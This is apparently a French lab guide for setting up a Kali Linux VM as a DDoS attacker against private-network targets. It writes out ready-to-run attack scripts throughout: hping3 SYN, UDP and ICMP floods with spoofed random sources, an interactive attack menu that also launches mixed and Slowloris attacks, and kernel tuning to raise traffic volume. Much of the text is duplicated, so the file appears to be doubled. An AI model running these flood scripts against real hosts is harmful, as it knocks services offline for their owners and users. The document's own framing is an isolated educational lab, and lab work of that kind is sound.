# Configuration VM Kali Linux (Attaquant)

## 🖥️ Informations VM
- **Rôle** : Machine d'attaque pour générer du trafic DDoS
- **IP suggérée** : 192.168.1.20
- **Services** : Outils d'attaque, scripts Python, monitoring

## 📋 Étapes de Configuration

### 1. Connexion et mise à jour initiale
```bash
# Se connecter à la VM Kali
ssh user@192.168.1.20

# Mise à jour du système Kali
sudo apt update && sudo apt upgrade -y
sudo apt install -y curl wget git vim htop
```

### 2. Configuration réseau
```bash
# Transférer le script de configuration réseau depuis Windows
# (Exécuter depuis Windows PowerShell)
scp scripts/network_config.sh user@192.168.1.20:~/

# Sur Kali, configurer le réseau
chmod +x network_config.sh
sudo ./network_config.sh kali --hosts --ssh

# Vérifier la configuration
ip addr show
ping -c 2 8.8.8.8
```

### 3. Installation des outils d'attaque réseau
```bash
# Outils d'attaque DDoS (la plupart sont déjà dans Kali)
sudo apt install -y hping3 nmap masscan
sudo apt install -y scapy python3-scapy
sudo apt install -y netcat-traditional netcat-openbsd

# Outils réseau supplémentaires
sudo apt install -y iptables-persistent
sudo apt install -y net-tools dsniff ettercap-text-only

# Vérifier les installations
hping3 --version
nmap --version
python3 -c "import scapy; print('Scapy OK')"
```

### 4. Configuration Python pour les scripts d'attaque
```bash
# Installer Python et pip
sudo apt install -y python3 python3-pip python3-venv

# Créer environnement pour les attaques
mkdir -p /home/$USER/ddos-attacks
cd /home/$USER/ddos-attacks
python3 -m venv venv
source venv/bin/activate

# Installer les dépendances Python
pip install --upgrade pip
pip install scapy psutil requests
pip install python-dateutil netifaces
```

### 5. Transférer et configurer les scripts d'attaque
```bash
# Depuis Windows, transférer les scripts
# (Exécuter depuis Windows PowerShell)
scp scripts/kali_attack_scripts.py user@192.168.1.20:/home/user/ddos-attacks/
scp vm_requirements.txt user@192.168.1.20:/home/user/ddos-attacks/

# Sur Kali, installer les dépendances
cd /home/$USER/ddos-attacks
source venv/bin/activate
pip install -r vm_requirements.txt

# Rendre le script principal exécutable
chmod +x kali_attack_scripts.py
```

### 6. Configuration système pour les attaques
```bash
# Optimisations réseau pour générer du trafic
sudo tee -a /etc/sysctl.conf << 'EOF'

# Configuration pour attaques DDoS
net.core.somaxconn = 65535
net.core.netdev_max_backlog = 5000
net.ipv4.ip_local_port_range = 1024 65000
net.core.rmem_max = 134217728
net.core.wmem_max = 134217728
net.ipv4.tcp_rmem = 4096 87380 134217728
net.ipv4.tcp_wmem = 4096 65536 134217728
EOF

# Appliquer les changements
sudo sysctl -p
```

### 7. Scripts d'attaque rapides avec hping3
```bash
# Scripts bash simples pour tests rapides
cd /home/$USER

# Script SYN Flood
tee syn_flood.sh << 'EOF'
#!/bin/bash
TARGET_IP=${1:-192.168.1.10}
TARGET_PORT=${2:-80}
DURATION=${3:-60}

echo "🔥 Lancement attaque SYN Flood vers $TARGET_IP:$TARGET_PORT pendant ${DURATION}s"
timeout $DURATION hping3 -c 10000 -d 120 -S -w 64 -p $TARGET_PORT --flood --rand-source $TARGET_IP
echo "✅ Attaque SYN Flood terminée"
EOF

# Script UDP Flood
tee udp_flood.sh << 'EOF'
#!/bin/bash
TARGET_IP=${1:-192.168.1.10}
TARGET_PORT=${2:-53}
DURATION=${3:-60}

echo "🔥 Lancement attaque UDP Flood vers $TARGET_IP:$TARGET_PORT pendant ${DURATION}s"
timeout $DURATION hping3 -2 -c 10000 -d 120 -p $TARGET_PORT --flood --rand-source $TARGET_IP
echo "✅ Attaque UDP Flood terminée"
EOF

# Script ICMP Flood
tee icmp_flood.sh << 'EOF'
#!/bin/bash
TARGET_IP=${1:-192.168.1.10}
DURATION=${2:-60}

echo "🔥 Lancement attaque ICMP Flood vers $TARGET_IP pendant ${DURATION}s"
timeout $DURATION hping3 -1 -c 10000 --flood --rand-source $TARGET_IP
echo "✅ Attaque ICMP Flood terminée"
EOF

# Script d'arrêt d'urgence
tee stop_attacks.sh << 'EOF'
#!/bin/bash
echo "🛑 Arrêt de toutes les attaques..."
sudo pkill -f hping3
sudo pkill -f nmap
sudo pkill -f masscan
sudo pkill -f python3.*attack
echo "✅ Toutes les attaques arrêtées"
EOF

# Rendre tous les scripts exécutables
chmod +x *.sh
```

### 8. Menu interactif pour faciliter l'utilisation
```bash
# Menu interactif pour les attaques
tee attack_menu.sh << 'EOF'
#!/bin/bash

show_banner() {
    echo "╔═══════════════════════════════════════════════════╗"
    echo "║              Kali Attack Controller               ║"
    echo "║                 DDoS Test Suite                   ║"
    echo "╚═══════════════════════════════════════════════════╝"
}

show_menu() {
    echo
    echo "🎯 Cibles disponibles:"
    echo "  1) Ubuntu Target (192.168.1.10)"
    echo "  2) Windows Dashboard (192.168.1.100)"
    echo
    echo "🔥 Types d'attaque:"
    echo "  a) SYN Flood Attack"
    echo "  b) UDP Flood Attack"  
    echo "  c) ICMP Flood Attack"
    echo "  d) Mixed Attack (Advanced)"
    echo "  e) Slowloris HTTP Attack"
    echo
    echo "🛠️ Utilitaires:"
    echo "  t) Test de connectivité"
    echo "  m) Monitor attaques en cours"
    echo "  s) Arrêter toutes les attaques"
    echo "  q) Quitter"
    echo
}

main() {
    show_banner
    TARGET="192.168.1.10"  # Cible par défaut
    
    while true; do
        show_menu
        read -p "Votre choix: " choice
        
        case $choice in
            1) TARGET="192.168.1.10" ;;
            2) TARGET="192.168.1.100" ;;
            
            a) 
                read -p "Durée (secondes, défaut: 60): " duration
                duration=${duration:-60}
                echo "Lancement SYN Flood vers $TARGET pendant ${duration}s..."
                ./syn_flood.sh $TARGET 80 $duration
                ;;
            b)
                read -p "Durée (secondes, défaut: 60): " duration
                duration=${duration:-60}
                echo "Lancement UDP Flood vers $TARGET pendant ${duration}s..."
                ./udp_flood.sh $TARGET 53 $duration
                ;;
            c)
                read -p "Durée (secondes, défaut: 60): " duration
                duration=${duration:-60}
                echo "Lancement ICMP Flood vers $TARGET pendant ${duration}s..."
                ./icmp_flood.sh $TARGET $duration
                ;;
            d)
                cd ddos-attacks && source venv/bin/activate
                sudo python3 kali_attack_scripts.py --target $TARGET --attack mixed --duration 120
                ;;
            e)
                cd ddos-attacks && source venv/bin/activate
                sudo python3 kali_attack_scripts.py --target $TARGET --attack slowloris --port 80 --duration 300
                ;;
            t)
                ./test_targets.sh
                ;;
            m)
                ./attack_monitor.sh
                ;;
            s)
                ./stop_attacks.sh
                ;;
            q)
                echo "Au revoir!"
                exit 0
                ;;
            *)
                echo "Option invalide!"
                ;;
        esac
        
        echo
        read -p "Appuyez sur Entrée pour continuer..."
    done
}

main
EOF

chmod +x attack_menu.sh
```

### 9. Scripts utilitaires
```bash
# Script de test de connectivité
tee test_targets.sh << 'EOF'
#!/bin/bash
echo "🎯 Test de connectivité vers les cibles..."

TARGETS=("192.168.1.10" "192.168.1.30" "192.168.1.100")
TARGET_NAMES=("Ubuntu-Target" "Debian-Supervisor" "Windows-Dashboard")

for i in "${!TARGETS[@]}"; do
    IP="${TARGETS[$i]}"
    NAME="${TARGET_NAMES[$i]}"
    
    echo -n "Testing $NAME ($IP): "
    if ping -c 1 -W 2 "$IP" > /dev/null 2>&1; then
        echo "✅ ACCESSIBLE"
        
        # Test des ports spécifiques selon la machine
        if [ "$IP" == "192.168.1.10" ]; then
            for port in 22 80 53; do
                nc -z -w 2 "$IP" "$port" 2>/dev/null && echo "  ✅ Port $port: OUVERT" || echo "  ❌ Port $port: FERMÉ"
            done
        elif [ "$IP" == "192.168.1.100" ]; then
            nc -z -w 2 "$IP" 5000 2>/dev/null && echo "  ✅ Port 5000: OUVERT" || echo "  ❌ Port 5000: FERMÉ"
        fi
    else
        echo "❌ INACCESSIBLE"
    fi
    echo
done
EOF

chmod +x test_targets.sh

# Script de monitoring des attaques
tee attack_monitor.sh << 'EOF'
#!/bin/bash
echo "📊 Monitoring des attaques en cours..."
echo "Appuyez sur Ctrl+C pour arrêter"

while true; do
    clear
    echo "=== $(date) ==="
    echo "🔥 Processus d'attaque:"
    ps aux | grep -E "(hping3|nmap|masscan|python3.*attack)" | grep -v grep | head -10
    
    echo -e "\n📈 Statistiques réseau (eth0):"
    cat /proc/net/dev | grep eth0 | awk '{print "TX: " $10 " packets, " $11 " bytes"}'
    
    echo -e "\n🎯 Connexions actives:"
    echo "Total connexions: $(netstat -an 2>/dev/null | wc -l)"
    
    echo -e "\n💾 Utilisation système:"
    top -bn1 | grep "load average" | head -1
    free -h | head -2
    
    sleep 5
done
EOF

chmod +x attack_monitor.sh
```

### 10. Tests et vérification
```bash
# Script de vérification complète de l'installation
tee check_kali_setup.sh << 'EOF'
#!/bin/bash
echo "=== Vérification Installation Kali Attack System ==="
echo "IP: $(ip route get 8.8.8.8 2>/dev/null | grep -oP 'src \K\S+' 2>/dev/null || echo 'N/A')"
echo "Hostname: $(hostname)"

echo -e "\n🔧 Outils d'attaque:"
command -v hping3 >/dev/null && echo "✅ hping3: INSTALLÉ" || echo "❌ hping3: MANQUANT"
command -v nmap >/dev/null && echo "✅ nmap: INSTALLÉ" || echo "❌ nmap: MANQUANT"
command -v nc >/dev/null && echo "✅ netcat: INSTALLÉ" || echo "❌ netcat: MANQUANT"

echo -e "\n🐍 Python Environment:"
if [ -d "/home/$USER/ddos-attacks/venv" ]; then
    cd /home/$USER/ddos-attacks && source venv/bin/activate
    python3 -c "import scapy, psutil; print('✅ Python deps: OK')" 2>/dev/null || echo "❌ Python deps: ERREUR"
else
    echo "❌ Environnement Python: NON CONFIGURÉ"
fi

echo -e "\n📜 Scripts d'attaque:"
ls -1 /home/$USER/*.sh 2>/dev/null | wc -l | xargs echo "Scripts bash disponibles:"
[ -f "/home/$USER/ddos-attacks/kali_attack_scripts.py" ] && echo "✅ Script Python: OK" || echo "❌ Script Python: MANQUANT"

echo -e "\n🎯 Connectivité cibles:"
ping -c 1 -W 2 192.168.1.10 >/dev/null 2>&1 && echo "✅ Ubuntu Target: ACCESSIBLE" || echo "❌ Ubuntu Target: INACCESSIBLE"
ping -c 1 -W 2 192.168.1.30 >/dev/null 2>&1 && echo "✅ Debian Supervisor: ACCESSIBLE" || echo "❌ Debian Supervisor: INACCESSIBLE"
ping -c 1 -W 2 192.168.1.100 >/dev/null 2>&1 && echo "✅ Windows Dashboard: ACCESSIBLE" || echo "❌ Windows Dashboard: INACCESSIBLE"

echo -e "\n✅ Configuration Kali terminée!"
EOF

chmod +x check_kali_setup.sh

# Exécuter la vérification
./check_kali_setup.sh
```

## ✅ Utilisation du système d'attaque

### Démarrage rapide
```bash
# Menu interactif (recommandé pour débutants)
./attack_menu.sh

# Attaques directes
./syn_flood.sh 192.168.1.10 80 60
./udp_flood.sh 192.168.1.10 53 60
./icmp_flood.sh 192.168.1.10 60

# Attaques avancées avec Python
cd ddos-attacks && source venv/bin/activate
sudo python3 kali_attack_scripts.py --target 192.168.1.10 --attack mixed --duration 120
```

### Monitoring des attaques
```bash
# Surveiller en temps réel
./attack_monitor.sh

# Vérifier les processus actifs
ps aux | grep -E "(hping3|python3.*attack)" | grep -v grep

# Statistiques réseau
watch -n 1 'cat /proc/net/dev | grep eth0'
```

### Commandes d'urgence
```bash
# Arrêt immédiat de toutes les attaques
./stop_attacks.sh

# Vérification que tout est arrêté
ps aux | grep -E "(hping3|attack)" | grep -v grep || echo "Aucune attaque active"
```

---
**💀 La VM Kali est maintenant prête pour lancer des attaques DDoS contrôlées!**

## ⚠️ Avertissement Sécurité
- **USAGE STRICTEMENT ÉDUCATIF** dans un environnement de test isolé
- Ne jamais attaquer des systèmes sans autorisation explicite
- Respectez les lois locales sur la sécurité informatique
- Ces outils peuvent causer des dommages - utilisez avec précaution

## 🔧 Dépannage courant

### Problème: Permission denied pour Scapy
```bash
# Solution: Utiliser sudo pour les attaques Python
sudo python3 kali_attack_scripts.py --target 192.168.1.10 --attack syn
```

### Problème: Connexion réseau échoue
```bash
# Vérifier la configuration réseau
ip addr show
ping -c 1 192.168.1.1  # Gateway
./test_targets.sh
```

### Problème: hping3 ne fonctionne pas
```bash
# Réinstaller hping3
sudo apt update && sudo apt install --reinstall hping3
hping3 --version
```

## 🖥️ Informations VM
- **Rôle** : Machine d'attaque pour générer du trafic DDoS
- **IP suggérée** : 192.168.1.20
- **Services** : Outils d'attaque, scripts Python, monitoring

## 📋 Étapes de Configuration

### 1. Connexion et mise à jour initiale
```bash
# Se connecter à la VM Kali
ssh user@192.168.1.20

# Mise à jour du système Kali
sudo apt update && sudo apt upgrade -y
sudo apt install -y curl wget git vim htop
```

### 2. Configuration réseau
```bash
# Transférer le script de configuration réseau depuis Windows
# (Exécuter depuis Windows PowerShell)
scp scripts/network_config.sh user@192.168.1.20:~/

# Sur Kali, configurer le réseau
chmod +x network_config.sh
sudo ./network_config.sh kali --hosts --ssh

# Vérifier la configuration
ip addr show
ping -c 2 8.8.8.8
```

### 3. Installation des outils d'attaque réseau
```bash
# Outils d'attaque DDoS (la plupart sont déjà dans Kali)
sudo apt install -y hping3 nmap masscan
sudo apt install -y scapy python3-scapy
sudo apt install -y netcat-traditional netcat-openbsd

# Outils réseau supplémentaires
sudo apt install -y iptables-persistent
sudo apt install -y net-tools dsniff ettercap-text-only

# Vérifier les installations
hping3 --version
nmap --version
python3 -c "import scapy; print('Scapy OK')"
```

### 4. Configuration Python pour les scripts d'attaque
```bash
# Installer Python et pip
sudo apt install -y python3 python3-pip python3-venv

# Créer environnement pour les attaques
mkdir -p /home/$USER/ddos-attacks
cd /home/$USER/ddos-attacks
python3 -m venv venv
source venv/bin/activate

# Installer les dépendances Python
pip install --upgrade pip
pip install scapy psutil requests
pip install python-dateutil netifaces
```

### 5. Transférer et configurer les scripts d'attaque
```bash
# Depuis Windows, transférer les scripts
# (Exécuter depuis Windows PowerShell)
scp scripts/kali_attack_scripts.py user@192.168.1.20:/home/user/ddos-attacks/
scp vm_requirements.txt user@192.168.1.20:/home/user/ddos-attacks/

# Sur Kali, installer les dépendances
cd /home/$USER/ddos-attacks
source venv/bin/activate
pip install -r vm_requirements.txt

# Rendre le script principal exécutable
chmod +x kali_attack_scripts.py
```

### 6. Configuration système pour les attaques
```bash
# Optimisations réseau pour générer du trafic
sudo tee -a /etc/sysctl.conf << 'EOF'

# Configuration pour attaques DDoS
net.core.somaxconn = 65535
net.core.netdev_max_backlog = 5000
net.ipv4.ip_local_port_range = 1024 65000
net.core.rmem_max = 134217728
net.core.wmem_max = 134217728
net.ipv4.tcp_rmem = 4096 87380 134217728
net.ipv4.tcp_wmem = 4096 65536 134217728
EOF

# Appliquer les changements
sudo sysctl -p
```

### 7. Scripts d'attaque rapides (compléments)
```bash
# Scripts bash simples pour tests rapides
cd /home/$USER

# Script SYN Flood avec hping3
tee syn_flood.sh << 'EOF'
#!/bin/bash
TARGET_IP=${1:-192.168.1.10}
TARGET_PORT=${2:-80}
DURATION=${3:-60}

echo "🔥 Lancement attaque SYN Flood vers $TARGET_IP:$TARGET_PORT pendant ${DURATION}s"
timeout $DURATION hping3 -c 10000 -d 120 -S -w 64 -p $TARGET_PORT --flood --rand-source $TARGET_IP
echo "✅ Attaque SYN Flood terminée"
EOF

# Script UDP Flood avec hping3
tee udp_flood.sh << 'EOF'
#!/bin/bash
TARGET_IP=${1:-192.168.1.10}
TARGET_PORT=${2:-53}
DURATION=${3:-60}

echo "🔥 Lancement attaque UDP Flood vers $TARGET_IP:$TARGET_PORT pendant ${DURATION}s"
timeout $DURATION hping3 -2 -c 10000 -d 120 -p $TARGET_PORT --flood --rand-source $TARGET_IP
echo "✅ Attaque UDP Flood terminée"
EOF

# Script ICMP Flood avec hping3
tee icmp_flood.sh << 'EOF'
#!/bin/bash
TARGET_IP=${1:-192.168.1.10}
DURATION=${2:-60}

echo "🔥 Lancement attaque ICMP Flood vers $TARGET_IP pendant ${DURATION}s"
timeout $DURATION hping3 -1 -c 10000 --flood --rand-source $TARGET_IP
echo "✅ Attaque ICMP Flood terminée"
EOF

# Script d'arrêt d'urgence
tee stop_attacks.sh << 'EOF'
#!/bin/bash
echo "🛑 Arrêt de toutes les attaques..."
sudo pkill -f hping3
sudo pkill -f nmap
sudo pkill -f masscan
sudo pkill -f python3.*attack
echo "✅ Toutes les attaques arrêtées"
EOF

# Rendre tous les scripts exécutables
chmod +x *.sh
```

### 8. Configuration des permissions root
```bash
# Donner les permissions nécessaires pour Scapy
# (nécessaire pour la génération de paquets raw)

# Vérifier si l'utilisateur peut utiliser sudo
sudo -l

# Configurer capabilities pour tcpdump/raw sockets
sudo setcap cap_net_raw,cap_net_admin=eip /usr/bin/python3.11  # Adapter la version Python
```

### 9. Outils de surveillance d'attaque
```bash
# Script de monitoring des attaques lancées
tee attack_monitor.sh << 'EOF'
#!/bin/bash
echo "📊 Monitoring des attaques en cours..."
echo "Processus d'attaque actifs:"

while true; do
    clear
    echo "=== $(date) ==="
    echo "🔥 Processus d'attaque:"
    ps aux | grep -E "(hping3|nmap|masscan|python3.*attack)" | grep -v grep
    
    echo -e "\n📈 Statistiques réseau:"
    cat /proc/net/dev | grep eth0
    
    echo -e "\n🎯 Connexions vers cible:"
    netstat -an | grep 192.168.1.10 | wc -l
    
    sleep 5
done
EOF

chmod +x attack_monitor.sh
```

### 10. Configuration des cibles par défaut
```bash
# Fichier de configuration des cibles
tee /home/$USER/ddos-attacks/targets.conf << 'EOF'
# Configuration des cibles d'attaque
DEFAULT_TARGET=192.168.1.10
UBUNTU_TARGET=192.168.1.10
WINDOWS_TARGET=192.168.1.100
DEBIAN_TARGET=192.168.1.30

# Ports communs à attaquer
WEB_PORTS=80,443,8080,8443
SSH_PORT=22
DNS_PORT=53
FTP_PORTS=21,22

# Durées d'attaque par défaut
SHORT_ATTACK=60
MEDIUM_ATTACK=300
LONG_ATTACK=600
EOF
```

### 11. Scripts de test de connectivité
```bash
# Script de test des cibles
tee test_targets.sh << 'EOF'
#!/bin/bash
echo "🎯 Test de connectivité vers les cibles..."

TARGETS=("192.168.1.10" "192.168.1.30" "192.168.1.100")
TARGET_NAMES=("Ubuntu-Target" "Debian-Supervisor" "Windows-Dashboard")

for i in "${!TARGETS[@]}"; do
    IP="${TARGETS[$i]}"
    NAME="${TARGET_NAMES[$i]}"
    
    echo -n "Testing $NAME ($IP): "
    if ping -c 1 -W 2 "$IP" > /dev/null 2>&1; then
        echo "✅ ACCESSIBLE"
        
        # Test des ports spécifiques
        if [ "$IP" == "192.168.1.10" ]; then
            # Ubuntu - test ports 22, 80, 53
            for port in 22 80 53; do
                nc -z -w 2 "$IP" "$port" && echo "  ✅ Port $port: OUVERT" || echo "  ❌ Port $port: FERMÉ"
            done
        fi
        
        if [ "$IP" == "192.168.1.100" ]; then
            # Windows - test port 5000 (API)
            nc -z -w 2 "$IP" 5000 && echo "  ✅ Port 5000: OUVERT" || echo "  ❌ Port 5000: FERMÉ"
        fi
    else
        echo "❌ INACCESSIBLE"
    fi
    echo
done
EOF

chmod +x test_targets.sh
```

### 12. Interface de gestion des attaques
```bash
# Menu interactif pour les attaques
tee attack_menu.sh << 'EOF'
#!/bin/bash

show_banner() {
    echo "╔═══════════════════════════════════════════════════╗"
    echo "║              Kali Attack Controller               ║"
    echo "║                 DDoS Test Suite                   ║"
    echo "╚═══════════════════════════════════════════════════╝"
}

show_menu() {
    echo
    echo "🎯 Cibles disponibles:"
    echo "  1) Ubuntu Target (192.168.1.10)"
    echo "  2) Windows Dashboard (192.168.1.100)"
    echo
    echo "🔥 Types d'attaque:"
    echo "  a) SYN Flood Attack"
    echo "  b) UDP Flood Attack"  
    echo "  c) ICMP Flood Attack"
    echo "  d) Mixed Attack (Advanced)"
    echo "  e) Slowloris HTTP Attack"
    echo
    echo "🛠️ Utilitaires:"
    echo "  t) Test de connectivité"
    echo "  m) Monitor attaques en cours"
    echo "  s) Arrêter toutes les attaques"
    echo "  q) Quitter"
    echo
}

main() {
    show_banner
    
    while true; do
        show_menu
        read -p "Votre choix: " choice
        
        case $choice in
            1) TARGET="192.168.1.10" ;;
            2) TARGET="192.168.1.100" ;;
            
            a) 
                read -p "Durée (secondes, défaut: 60): " duration
                duration=${duration:-60}
                echo "Lancement SYN Flood vers $TARGET pendant ${duration}s..."
                ./syn_flood.sh $TARGET 80 $duration
                ;;
            b)
                read -p "Durée (secondes, défaut: 60): " duration
                duration=${duration:-60}
                echo "Lancement UDP Flood vers $TARGET pendant ${duration}s..."
                ./udp_flood.sh $TARGET 53 $duration
                ;;
            c)
                read -p "Durée (secondes, défaut: 60): " duration
                duration=${duration:-60}
                echo "Lancement ICMP Flood vers $TARGET pendant ${duration}s..."
                ./icmp_flood.sh $TARGET $duration
                ;;
            d)
                cd ddos-attacks && source venv/bin/activate
                python3 kali_attack_scripts.py --target $TARGET --attack mixed --duration 120
                ;;
            e)
                cd ddos-attacks && source venv/bin/activate
                python3 kali_attack_scripts.py --target $TARGET --attack slowloris --port 80 --duration 300
                ;;
            t)
                ./test_targets.sh
                ;;
            m)
                ./attack_monitor.sh
                ;;
            s)
                ./stop_attacks.sh
                ;;
            q)
                echo "Au revoir!"
                exit 0
                ;;
            *)
                echo "Option invalide!"
                ;;
        esac
        
        echo
        read -p "Appuyez sur Entrée pour continuer..."
    done
}

TARGET="192.168.1.10"  # Cible par défaut
main
EOF

chmod +x attack_menu.sh
```

### 13. Tests de fonctionnement
```bash
# Test des outils de base
echo "🧪 Test des outils d'attaque..."

# Test hping3
hping3 -c 1 192.168.1.10
echo "✅ hping3 testé"

# Test Scapy
cd ddos-attacks && source venv/bin/activate
python3 -c "from scapy.all import *; print('✅ Scapy importé avec succès')"

# Test script principal
python3 kali_attack_scripts.py --help
echo "✅ Script principal testé"

# Test connectivité
../test_targets.sh
```

### 14. Configuration sécurisée
```bash
# Configurer le firewall pour sortir uniquement
sudo ufw --force reset
sudo ufw default deny incoming
sudo ufw default allow outgoing
sudo ufw allow 22/tcp  # SSH entrant
sudo ufw --force enable

# Créer logs d'attaque
mkdir -p /home/$USER/attack-logs
```

## ✅ Vérification de l'installation

```bash
# Script de vérification complète
tee check_kali_setup.sh << 'EOF'
#!/bin/bash
echo "=== Vérification Installation Kali Attack System ==="
echo "IP: $(ip route get 8.8.8.8 | grep -oP 'src \K\S+')"
echo "Hostname: $(hostname)"

echo -e "\n🔧 Outils d'attaque:"
command -v hping3 >/dev/null && echo "✅ hping3: INSTALLÉ" || echo "❌ hping3: MANQUANT"
command -v nmap >/dev/null && echo "✅ nmap: INSTALLÉ" || echo "❌ nmap: MANQUANT"
command -v masscan >/dev/null && echo "✅ masscan: INSTALLÉ" || echo "❌ masscan: MANQUANT"

echo -e "\n🐍 Python Environment:"
cd /home/$USER/ddos-attacks && source venv/bin/activate
python3 -c "import scapy, psutil; print('✅ Python deps: OK')" 2>/dev/null || echo "❌ Python deps: ERREUR"

echo -e "\n📜 Scripts d'attaque:"
ls -la /home/$USER/*.sh | wc -l | xargs echo "Scripts bash disponibles:"
ls -la /home/$USER/ddos-attacks/kali_attack_scripts.py >/dev/null && echo "✅ Script Python: OK" || echo "❌ Script Python: MANQUANT"

echo -e "\n🎯 Connectivité cibles:"
ping -c 1 -W 2 192.168.1.10 >/dev/null && echo "✅ Ubuntu Target: ACCESSIBLE" || echo "❌ Ubuntu Target: INACCESSIBLE"
ping -c 1 -W 2 192.168.1.30 >/dev/null && echo "✅ Debian Supervisor: ACCESSIBLE" || echo "❌ Debian Supervisor: INACCESSIBLE"
ping -c 1 -W 2 192.168.1.100 >/dev/null && echo "✅ Windows Dashboard: ACCESSIBLE" || echo "❌ Windows Dashboard: INACCESSIBLE"

echo -e "\n✅ Configuration Kali terminée!"
EOF

chmod +x check_kali_setup.sh
./check_kali_setup.sh
```

## 🔧 Commandes utiles

### Attaques rapides
```bash
# Menu interactif
./attack_menu.sh

# Attaques directes avec hping3
./syn_flood.sh 192.168.1.10 80 60
./udp_flood.sh 192.168.1.10 53 60
./icmp_flood.sh 192.168.1.10 60

# Attaques avancées avec Python
cd ddos-attacks && source venv/bin/activate
sudo python3 kali_attack_scripts.py --target 192.168.1.10 --attack mixed --duration 120
```

### Monitoring des attaques
```bash
# Surveiller les attaques en cours
./attack_monitor.sh

# Voir les processus d'attaque
ps aux | grep -E "(hping3|python3.*attack)"

# Statistiques réseau
watch -n 1 'cat /proc/net/dev | grep eth0'
```

### Arrêt et nettoyage
```bash
# Arrêt d'urgence
./stop_attacks.sh

# Nettoyage des logs
find /home/$USER/attack-logs -name "*.log" -mtime +7 -delete

# Redémarrage réseau si nécessaire
sudo systemctl restart networking
```

### Tests et validation
```bash
# Test connectivité complète
./test_targets.sh

# Vérification système
./check_kali_setup.sh

# Test d'attaque courte (10 secondes)
./syn_flood.sh 192.168.1.10 80 10
```

---
**💀 La VM Kali est maintenant prête pour lancer des attaques DDoS contrôlées!**

## ⚠️ Avertissement Sécurité
- Utilisez uniquement dans un environnement de test isolé
- Ne jamais attaquer des systèmes sans autorisation
- Respectez les lois locales sur la sécurité informatique
- Ces outils sont à des fins éducatives uniquement